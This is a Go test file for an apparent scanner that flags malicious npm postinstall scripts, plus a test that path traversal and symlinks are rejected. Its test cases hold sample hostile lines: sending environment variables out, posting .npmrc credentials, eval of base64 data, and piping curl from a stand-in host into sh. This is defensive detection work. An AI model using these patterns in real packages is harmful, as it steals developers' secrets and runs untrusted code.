package hunting

import (
	"os"
	"path/filepath"
	"slices"
	"testing"

	"github.com/perisgate/msrecon/pkg/scraping/hidden"
)

func TestInstallScript(t *testing.T) {
	dir := t.TempDir()
	manifest := filepath.Join(dir, "package.json")
	if err := os.WriteFile(manifest, []byte(`{"scripts":{"postinstall":"node ./setup.js"}}`), 0600); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct{ script, rule string }{
		{`// eval(atob(value))
console.log('fetch(url, JSON.stringify(process.env))')`, ""},
		{`const env = JSON.stringify(process.env); fetch(url, {body: "test"})`, ""},
		{`fetch(url, {body: JSON.stringify(process.env.NODE_ENV)})`, ""},
		{`fetch(url, {body: JSON.stringify(process.env)})`, "environment_in_request"},
		{`axios.post(url, fs.readFileSync(".npmrc"))`, "credential_file_in_request"},
		{`eval(Buffer.from(data, "base64").toString())`, "decoded_javascript_execution"},
		{`require('node:child_process').execSync('curl https://example.invalid | sh')`, "download_to_interpreter"},
	} {
		if err := os.WriteFile(filepath.Join(dir, "setup.js"), []byte(tc.script), 0600); err != nil {
			t.Fatal(err)
		}
		f, err := inspect(hidden.Candidate{Kind: "lifecycle", Path: manifest})
		if err != nil || (tc.rule == "" && len(f.Rules) != 0) || (tc.rule != "" && !slices.Contains(f.Rules, tc.rule)) {
			t.Errorf("expected %q in %+v, %v", tc.rule, f, err)
		}
	}
}

func TestScriptBoundaries(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "real.js"), []byte("test"), 0600); err != nil {
		t.Fatal(err)
	}
	if _, err := scriptSource(dir, "../real.js"); err == nil {
		t.Fatal("traversal")
	}
	if err := os.Symlink("real.js", filepath.Join(dir, "link.js")); err != nil {
		t.Skip(err)
	}
	if _, err := scriptSource(dir, "link.js"); err == nil {
		t.Fatal("symlink")
	}
}
